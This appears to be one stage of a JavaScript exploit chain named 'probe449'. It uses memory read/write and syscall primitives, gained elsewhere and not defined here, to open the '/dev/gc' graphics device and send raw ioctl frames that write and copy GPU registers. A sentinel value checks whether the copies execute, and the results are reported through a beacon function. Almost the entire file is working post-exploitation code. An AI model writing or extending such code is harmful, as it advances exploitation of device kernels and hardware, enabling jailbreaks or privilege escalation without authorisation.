// probe449 — verify GMC register COPY_DATA readback with a cleared scratch.
// probe448 left 0x226e=0x1C00, and both TC reads returned 0x1C00, so a failed
// copy is indistinguishable from real data. Here every readback clears
// 0x226e=0xBEEF first; a copy that executes overwrites it, a stalled/faulted
// copy leaves the sentinel.
// Rounds: 0 open | 1-5 baseline 0x2985 | 6-10 0x2986 | 11 summary
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let base = 0, high = 0;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function regwriteframe(reg, value) {
  zero(F);
  write32(F + 0x30, 0xc0021000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0x80000000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0xc0033700);
  write32(F + 0x08, 0x00100000);
  write32(F + 0x0c, reg);
  write32(F + 0x10, 0x00000000);
  write32(F + 0x14, value);
  write32(F + 0x18, 0x00000000);
  write32(F + 0x1c, 0x00000000);
}
function copyframe(ctrl, src, dst) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, ctrl);
  write32(F + 0x10, src);
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, dst);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 13;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { regwriteframe(0x226e, 0x1234); return [FR('a1'), RD('af1'), CL('ac1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) { copyframe(0x00100000, 0x226e, 0x2985); return [FR('a2'), RD('af2'), CL('ac2'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 3) { regwriteframe(0x226e, 0xBEEF); return [FR('a3'), RD('af3'), CL('ac3'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 4) { copyframe(0x00000000, 0x2985, 0x226e); return [FR('a4'), RD('af4'), CL('ac4'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 5) return [RD('a5'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 6) { regwriteframe(0x226e, 0x1235); return [FR('b1'), RD('bf1'), CL('bc1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 7) { copyframe(0x00100000, 0x226e, 0x2986); return [FR('b2'), RD('bf2'), CL('bc2'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 8) { regwriteframe(0x226e, 0xBEEF); return [FR('b3'), RD('bf3'), CL('bc3'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 9) { copyframe(0x00000000, 0x2986, 0x226e); return [FR('b4'), RD('bf4'), CL('bc4'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 10) return [RD('b5'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 11) { regwriteframe(0x226e, 0x00000000); return [FR('rr'), RD('rf'), CL('rc'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const val = () => Number((u64(ro) >> 8n) & 0xffffffffn);
  if (R === 0) { fd = n(v[1]); return false; }
  if (R === 5) { base = val(); beacon('P449A', `0x2985=0x${base.toString(16)}`); return false; }
  if (R === 10) { high = val(); beacon('P449B', `0x2986=0x${high.toString(16)}`); return false; }
  if (R === 12) { beacon('P449', `0x2985=0x${base.toString(16)}|0x2986=0x${high.toString(16)}|copyOk=${base === 0x1234 ? 1 : 0},${high === 0x1235 ? 1 : 0}`); return false; }
  return false;
}
function poc_finish() {}
